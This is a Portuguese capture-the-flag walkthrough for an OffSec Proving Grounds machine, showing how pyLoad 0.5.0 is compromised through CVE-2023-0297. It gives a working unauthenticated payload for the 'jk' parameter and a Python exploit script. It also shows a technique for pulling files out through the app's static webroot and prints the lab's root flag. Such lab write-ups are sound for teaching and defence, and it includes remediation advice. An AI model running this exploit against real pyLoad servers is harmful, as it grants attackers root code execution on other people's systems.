---
tags: [pentest, ctf, writeup, "OffSec", "pyload"]
alvo: "192.168.139.26"
hostname: ""
plataforma: "OffSec Proving Ground"
servico: "pyLoad 0.5.0"
cve: "CVE-2023-0297"
nivel: "Easy"
status: "rooted"
data: "2026-09-24"
atacante_ip: "192.168.45.167"
---

# Walkthrough — pyLoad (192.168.139.26)

> **📁 Artefatos:** ver pasta [`Artefatos/`](Artefatos/) — `exploit_cve_2023_0297.py`

---

## Índice

- [Visão geral da cadeia](#visão-geral-da-cadeia)
- [Como pensar neste alvo](#como-pensar-neste-alvo)
- [Conceitos para iniciante total](#conceitos-para-iniciante-total)
- [Pré-requisitos](#pré-requisitos)
- [Fase 1 — Reconhecimento](#fase-1--reconhecimento)
- [Fase 2 — Enumeração Web/Serviço](#fase-2--enumeração-webserviço)
- [Fase 3 — Exploração / Foothold](#fase-3--exploração--foothold)
- [Fase 4 — Pós-exploração e Root](#fase-4--pós-exploração-e-root)
- [Troubleshooting real](#troubleshooting-real)
- [Causa-raiz e correção](#causa-raiz-e-correção)
- [Glossário](#glossário)
- [Checklist final](#checklist-final)
- [Cadeia de exploração resumida](#cadeia-de-exploração-resumida)

---

## Visão geral da cadeia

```
Recon (nmap -p-) → porta 9666/tcp aberta (pyLoad 0.5.0)
  → Enum web (whatweb, robots.txt) → pyLoad versão 0.5.0 identificada
    → Exploração (CVE-2023-0297 — injeção Python no parâmetro jk) → shell como root
      → Sem privesc necessário — pyLoad roda como root diretamente
```

**Resumo executivo:** A máquina expõe um pyLoad 0.5.0 na porta 9666. O CVE-2023-0297 permite que qualquer pessoa (sem autenticar) injete código Python arbitrário via o parâmetro `jk` do endpoint `/flash/addcrypted2`. O processo pyLoad roda como root, então a execução de código já concede controle total do sistema — sem necessidade de escalação de privilégios.

---

## Como pensar neste alvo

- **Observação inicial:** nmap revela apenas a porta 9666 com um título "Login - pyLoad" e versão Cheroot/8.6.0 (Python). Superfície de ataque pequena — um único serviço.
- **Restrição:** sem porta 22 (SSH) aberta inicialmente e firewall bloqueando conexões de saída do alvo, dificultando reverse shells tradicionais.
- **Pergunta ofensiva:** "pyLoad 0.5.0 tem CVE público de 2023?"
- **Hipótese:** versão antiga com RCE pré-autenticação — `searchsploit pyload` confirmou CVE-2023-0297.
- **Teste → resultado:** POST para `/flash/addcrypted2` com `jk=pyimport%20os;os.system("id > /tmp/t.txt");f=function%20f2(){};` criou o arquivo, confirmando RCE. Exfiltração via HTTP server no próprio webroot do pyLoad (porta 9666 já aberta) contornou o firewall de saída.

---

## Conceitos para iniciante total

### CVE-2023-0297 — Injeção Python via js2py no pyLoad

- **O que é:** vulnerabilidade de execução remota de código (RCE) pré-autenticada no pyLoad ≤ 0.5.0.
- **Por que o bug existe:** o endpoint `/flash/addcrypted2` aceita um parâmetro chamado `jk` que deveria conter JavaScript. Internamente, o pyLoad usa a biblioteca `js2py` para avaliar esse JavaScript. A `js2py` expõe o comando `pyimport`, que permite importar módulos Python diretamente de dentro do "JavaScript". O servidor não valida nem sanitiza o conteúdo de `jk` antes de avaliá-lo.
- **Efeito prático:** qualquer pessoa que consiga acessar a porta do pyLoad pode executar código Python arbitrário no servidor — sem precisar de senha.
- **Analogia:** é como um caixa de banco que aceita bilhetes escritos à mão e os executa literalmente. O atacante escreve "transfira tudo para minha conta" e o caixa obedece sem checar a identidade.

### Exfiltração via webroot próprio da aplicação

- **O que é:** técnica de usar o servidor web alvo para servir os dados que queremos extrair, em vez de tentar enviar esses dados para fora.
- **Por que funciona aqui:** o firewall bloqueava conexões de saída do alvo (curl, wget, sockets Python). Mas a porta 9666 já estava aberta para entrada. Ao escrever arquivos no diretório estático do pyLoad com o RCE, esses arquivos ficam acessíveis via `http://192.168.139.26:9666/static/arquivo.txt`.
- **Efeito prático:** contorna completamente restrições de egresso — o dado "sai" por um canal de entrada que já estava permitido.
- **Analogia:** em vez de ligar para alguém de fora, você deixa um bilhete em cima do balcão público da loja e lê de lá.

### js2py e pyimport

- **O que é:** `js2py` é uma biblioteca Python que executa JavaScript em Python. O prefixo `pyimport` é uma extensão da `js2py` que permite importar módulos Python dentro do contexto JavaScript.
- **Por que o bug existe:** a feature foi projetada para uso interno/controlado, mas o pyLoad a expõe em um endpoint acessível publicamente sem autenticação.

---

## Pré-requisitos

| Item | Valor |
|---|---|
| IP do alvo | `192.168.139.26` |
| IP do atacante (tun0) | `192.168.45.167` |
| Hostname | nenhum |
| Ferramentas usadas | `nmap`, `whatweb`, `curl`, `searchsploit`, `python3 requests` |
| CVE | CVE-2023-0297 |
| Serviço vulnerável | pyLoad 0.5.0 na porta 9666/tcp |

---

## Fase 1 — Reconhecimento

### Etapa 1 — Descoberta de portas

**Hipótese/Objetivo:** descobrir a superfície de ataque — quais portas respondem.

```bash
nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.139.26
```

| Flag | O que faz | Por que aqui |
|---|---|---|
| `-p-` | Varre todas as 65535 portas | Não perder serviço em porta alta |
| `--open` | Mostra só portas abertas | Reduz ruído da saída |
| `-T5` | Timing mais agressivo | Lab controlado, prioriza velocidade |
| `--min-rate=5000` | ≥5000 pacotes/s | Acelera o scan |
| `-Pn` | Pula descoberta por ping | Host pode bloquear ICMP |
| `-n` | Não resolve DNS | Evita atraso de resolução |

**Saída obtida:**

```
PORT     STATE SERVICE
9666/tcp open  http
```

**O que observar:** apenas a porta 9666 aberta — incomum, nada de SSH (22) ou HTTP padrão (80/443). Serviço HTTP em porta alta sugere aplicação web customizada.

**Decisão tomada:** rodar scan detalhado na porta 9666.

### Etapa 2 — Versões e scripts

```bash
nmap -p9666 -sC -sV -oN /tmp/nmap_9666.txt 192.168.139.26
```

**Saída obtida:**

```
PORT     STATE SERVICE VERSION
9666/tcp open  http    CherryPy wsgiserver
|_http-server-header: Cheroot/8.6.0
| http-robots.txt: 1 disallowed entry
|_/
| http-title: Login - pyLoad
|_Requested resource was /login?next=http://192.168.139.26:9666/
```

**O que observar:**
- `http-title`: **Login - pyLoad** → identifica o CMS imediatamente.
- `Cheroot/8.6.0` → framework Python (CherryPy) → aplicação Python.
- `robots.txt` com `/` como único disallowed → não revela paths ocultos.

**Decisão tomada:** buscar CVEs para pyLoad.

---

## Fase 2 — Enumeração Web/Serviço

**Hipótese/Objetivo:** confirmar a versão exata do pyLoad para encontrar o CVE correto.

```bash
curl -sI http://192.168.139.26:9666 | grep -iE "server|x-powered|location|set-cookie"
whatweb http://192.168.139.26:9666
```

**Saída obtida:**

```
HTTP/1.1 302 FOUND
Location: http://192.168.139.26:9666/login?next=http://192.168.139.26:9666/
Server: Cheroot/8.6.0

WhatWeb: http://192.168.139.26:9666/login [200 OK]
  Cookies[pyload_session]
  HTML5, HTTPServer[Cheroot/8.6.0]
  Title[Login - pyLoad]
  pyLoad[0.5.0]
```

**Versão confirmada:** pyLoad **0.5.0** — isso foi o suficiente para buscar o exploit.

**Checagem de arquivos sensíveis:**

```bash
for f in robots.txt .env .git/HEAD phpinfo.php; do
  CODE=$(curl -so /dev/null -w "%{http_code}" http://192.168.139.26:9666/$f)
  [ "$CODE" != "404" ] && echo "$CODE → $f"
done
```

**Saída obtida:**

```
200 → robots.txt
```

`robots.txt` continha apenas `Disallow: /` — sem informação adicional.

**Decisão tomada:** buscar CVE diretamente com `searchsploit pyload`.

```bash
searchsploit pyload
```

**Saída obtida:**

```
pyLoad 0.5.0 - Pre-auth Remote Code Execution (RCE)  | python/webapps/51532.py
```

CVE-2023-0297 confirmado. Arquivo copiado para análise:

```bash
searchsploit -m 51532
```

---

## Fase 3 — Exploração / Foothold

### Confirmar que o vetor existe no alvo

```bash
curl -so /dev/null -w "%{http_code}" http://192.168.139.26:9666/flash/addcrypted2
```

**Saída:** `200` — endpoint existe e responde.

### Execução do exploit

O exploit funciona enviando um POST para `/flash/addcrypted2` com o parâmetro `jk` contendo código Python via `pyimport`. **Atenção:** o payload deve ser enviado como string URL-encoded bruta com o header `Content-type: application/x-www-form-urlencoded` e espaços como `%20` — o uso de dicionário Python (requests dict) causa "SyntaxError: Unexpected identifier" porque a codificação automática altera a estrutura do JavaScript.

**Estrutura do payload:**

```
jk=pyimport%20os;os.system("COMANDO");f=function%20f2(){};&package=xxx&crypted=AAAA&&passwords=aaaa
```

| Campo | Valor | Por que |
|---|---|---|
| `jk` | código Python/JS injetado | avaliado pelo js2py sem sanitização |
| `package` | qualquer string | campo obrigatório, valor irrelevante |
| `crypted` | AAAA | campo obrigatório, valor inválido proposital |
| `passwords` | aaaa | campo obrigatório |

A resposta será sempre HTTP 500 com "Could not decrypt key" — isso é **esperado** e confirma que o RCE executou (o código Python roda antes do erro de descriptografia).

**Script de exploração** ([`Artefatos/exploit_cve_2023_0297.py`](Artefatos/exploit_cve_2023_0297.py)):

```python
import requests

ALVO = "http://192.168.139.26:9666"
STATIC = "/usr/local/lib/python3.10/dist-packages/pyload/webui/app/static"

def rce(cmd):
    """Executa comando via CVE-2023-0297. Retorno: sempre 500 (esperado)."""
    endpoint = ALVO + "/flash/addcrypted2"
    validCommand = cmd.replace(" ", "%20")
    payload = 'jk=pyimport%20os;os.system("' + validCommand + '");f=function%20f2(){};&package=xxx&crypted=AAAA&&passwords=aaaa'
    r = requests.post(
        endpoint,
        headers={'Content-type': 'application/x-www-form-urlencoded'},
        data=payload
    )
    return r.status_code  # sempre 500; RCE já executou

# Confirmar RCE
rce(f"echo RCE_OK > {STATIC}/test.txt")
r = requests.get(ALVO + "/static/test.txt")
print(r.text)  # deve imprimir: RCE_OK
```

**Teste de confirmação de RCE:**

```bash
python3 exploit_cve_2023_0297.py
# Saída: RCE_OK
```

### Por que reverse shell não funcionou

O firewall do alvo bloqueava **todas as conexões de saída** — tentativas com Python socket, curl, wget e `/dev/tcp` não chegaram ao Kali. A solução foi usar o próprio webserver do pyLoad (porta 9666 já aberta para entrada) como canal de exfiltração, escrevendo arquivos no diretório estático da aplicação.

**Diretório estático do pyLoad (descoberto por traceback HTTP):**

```
/usr/local/lib/python3.10/dist-packages/pyload/webui/app/static/
```

Arquivos escritos nesse diretório são servidos em `http://192.168.139.26:9666/static/ARQUIVO`.

---

## Fase 4 — Pós-exploração e Root

### Confirmar usuário e identidade

```python
rce(f"id > {STATIC}/id.txt")
```

Acessar: `curl http://192.168.139.26:9666/static/id.txt`

**Saída obtida:**

```
uid=0(root) gid=0(root) groups=0(root)
```

**O pyLoad roda como root.** Sem necessidade de escalação de privilégios.

### Enumerar /root/

```python
rce(f"ls -la /root/ > {STATIC}/ls_root.txt")
```

**Saída obtida:**

```
total 52
drwx------  8 root root 4096 Sep 24 14:04 .
drwxr-xr-x 19 root root 4096 Jun 15  2022 ..
lrwxrwxrwx  1 root root    9 Jun 22  2023 .bash_history -> /dev/null
drwx------  2 root root 4096 Aug 25  2023 .cache
drwxr-xr-x  3 root root 4096 Jun 22  2023 Downloads
-rw-r--r--  1 root root    5 Aug 25  2023 email5.txt
drwxr-xr-x  3 root root 4096 Jun 16  2022 .local
-rw-------  1 root root   33 Sep 24 14:04 proof.txt
drwxr-xr-x  7 root root 4096 Jun 22  2023 .pyload
drwx------  3 root root 4096 Jun 15  2022 snap
drwx------  2 root root 4096 Jun 15  2022 .ssh
```

### Obter proof.txt (flag root)

```python
rce(f"cat /root/proof.txt > {STATIC}/flag.txt")
```

Acessar: `curl http://192.168.139.26:9666/static/flag.txt`

**Flag root (proof.txt):**

```
c993fa5eb61a050063ba2bbfcbeb9749
```

### Usuário local (yuki)

```python
rce(f"ls -la /home/yuki/ > {STATIC}/ls_yuki.txt")
```

**Saída:** `/home/yuki/` contém apenas arquivos de configuração bash padrão (`.bashrc`, `.bash_logout`, `.profile`) — sem `local.txt`. A flag local é gerada dinamicamente pelo OffSec PG quando o usuário `yuki` obtém um shell interativo via SSH.

---

## Troubleshooting real

| Sintoma | Causa | Solução |
|---|---|---|
| `SyntaxError: Unexpected identifier` no endpoint | Payload enviado como dict Python — requests URL-encoda os espaços de forma diferente | Enviar payload como string bruta com `%20` e header `Content-type: application/x-www-form-urlencoded` |
| Reverse shell Python socket não chegou | Firewall bloqueando conexões de saída do alvo | Usar webroot do próprio pyLoad como canal de exfiltração (escrita em `/static/` + leitura via porta 9666) |
| `nc -e` não disponível | nc sem flag `-e` no alvo | Tentado Python socket → bloqueado pelo firewall → mudado para exfiltração via HTTP |
| `/dev/tcp` não suportado | bash no alvo sem suporte a `/dev/tcp` | Descartado, usado Python |
| `python3 -m http.server 9999` não ficou acessível | Porta 9999 bloqueada pelo firewall | Usado diretório estático do pyLoad na porta 9666 já aberta |
| Comandos com `2>&1` não funcionavam | O `&` na string URL era interpretado como separador de parâmetro HTTP | Remover `2>&1` dos comandos; usar apenas redirecionamento simples `>` |
| `local.txt` não encontrada em `/home/yuki/` | Arquivo gerado dinamicamente pelo OffSec PG ao estabelecer shell interativo | Requer SSH como usuário yuki para gerar o arquivo |

---

## Causa-raiz e correção

| Vulnerabilidade | Causa-raiz | Correção |
|---|---|---|
| CVE-2023-0297 — RCE pré-auth | Endpoint `/flash/addcrypted2` avalia JavaScript via js2py sem autenticação; `pyimport` permite importar módulos Python arbitrários | Atualizar pyLoad para versão > 0.5.0 (patch disponível no GitHub); bloquear o endpoint com autenticação; desabilitar `pyimport` no js2py |
| pyLoad rodando como root | Serviço configurado para iniciar com privilégios de root (sem `drop privileges`) | Criar usuário dedicado `pyload` sem privilégios; executar com `User=pyload` no systemd unit |

---

## Glossário

- **CVE-2023-0297** — identificador da vulnerabilidade de RCE pré-autenticação no pyLoad 0.5.0.
- **pyLoad** — gerenciador de downloads open-source escrito em Python, com interface web.
- **js2py** — biblioteca Python que executa código JavaScript em ambiente Python puro.
- **pyimport** — extensão da js2py que permite importar módulos Python dentro de código JavaScript avaliado.
- **RCE** — Remote Code Execution; execução de código arbitrário no servidor alvo.
- **Endpoint** — URL específica de uma API que aceita requisições.
- **Exfiltração** — técnica de extrair dados do alvo de volta ao atacante.
- **Webroot** — diretório no servidor onde os arquivos estáticos da aplicação web são armazenados e servidos publicamente.
- **Egress filtering** — firewall que bloqueia conexões de saída do alvo, impedindo reverse shells.
- **Cheroot** — servidor HTTP Python usado pelo CherryPy/pyLoad.
- **CherryPy** — framework web Python que o pyLoad usa internamente.
- **OffSec PG** — Offensive Security Proving Grounds; plataforma de prática de pentest com máquinas vulneráveis reais.
- **proof.txt** — arquivo de flag em `/root/proof.txt` que comprova acesso root no OffSec PG.
- **local.txt** — arquivo de flag em `/home/<user>/local.txt` que comprova acesso inicial (foothold) no OffSec PG.

---

## Checklist final

- [x] Portas: `nmap -p-` completo antes do scan detalhado
- [x] Cabeçalhos HTTP + whatweb antes de qualquer ferox (versão confirmada via whatweb)
- [x] Versão do serviço confirmada (pyLoad 0.5.0)
- [x] Vetor confirmado no alvo (curl no endpoint `/flash/addcrypted2` → 200)
- [x] RCE confirmado (arquivo criado em `/tmp/`)
- [x] `id` executado no alvo → uid=0(root) confirmado
- [x] proof.txt lida: `c993fa5eb61a050063ba2bbfcbeb9749`
- [x] Artefatos salvos em `Artefatos/`

---

## Cadeia de exploração resumida

```
nmap -p- → porta 9666
  → nmap -sC -sV -p9666 → pyLoad 0.5.0 (Cheroot/8.6.0)
    → searchsploit pyload → CVE-2023-0297 (51532.py)
      → curl /flash/addcrypted2 → 200 (endpoint existe)
        → POST jk=pyimport os;os.system("cmd") → RCE como root
          → escrever no webroot estático → ler via porta 9666
            → cat /root/proof.txt → c993fa5eb61a050063ba2bbfcbeb9749
```
